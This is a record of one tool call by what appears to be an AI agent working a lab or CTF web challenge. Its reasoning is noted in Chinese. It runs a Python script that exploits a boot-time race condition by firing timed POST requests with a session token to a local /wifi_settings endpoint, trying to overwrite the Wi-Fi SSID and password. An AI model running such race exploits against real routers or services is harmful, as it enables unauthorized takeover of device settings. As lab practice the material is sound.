# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"时序竞态: 首个 POST 触发 1.5s 延迟翻转 booting 标志, 在窗口内发第二个 POST","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport socket, threading, time, re\n\ndef recv_all(s, wait=2.0):\n    s.settimeout(wait)\n    data = b\"\"\n    try:\n        while True:\n            d = s.recv(65536)\n            if not d: break\n            data += d\n    except socket.timeout: pass\n    return data\n\ntok = \"4DcbaV8oziQ7-oTWqTX_PTu1uY--RCxoUTGYvIYNu8M\"\n\ndef post(delay):\n    time.sleep(delay)\n    body = \"ssid=attacker\u0026password=pwned\u0026security=None\"\n    s = socket.create_connection((\"127.0.0.1\",32881), timeout=10)\n    s.sendall(f\"POST /wifi_settings HTTP/1.1\\r\\nHost: 127.0.0.1:32881\\r\\nCookie: session={tok}\\r\\nContent-Type: application/x-www-form-urlencoded\\r\\nContent-Length: {len(body)}\\r\\n\\r\\n{body}\".encode())\n    d = recv_all(s)\n    s.close()\n    booting = b\"still booting\" in d\n    st = d.split(b\"\\r\\n\")[0][:35]\n    m = re.search(rb'modal-body\"\u003e(.*?)\u003c/div', d, re.S)\n    modal = m.group(1).strip()[:80] if m else b\"\"\n    return booting, st, modal\n\nfor offset in [1.0, 1.2, 1.3, 1.4, 1.45, 1.5, 1.6]:\n    r1 = post(0)\n    r2 = post(offset)\n    print(f\"offset={offset}: r1 booting={r1[0]} {r1[1]} modal={r1[2]}\")\n    print(f\"           r2 booting={r2[0]} {r2[1]} modal={r2[2]}\")\n    if not r2[0]:\n        print(\"HIT at offset\", offset)\n        break\nEOF"},"identifier":"timed_wifi_race"}
```

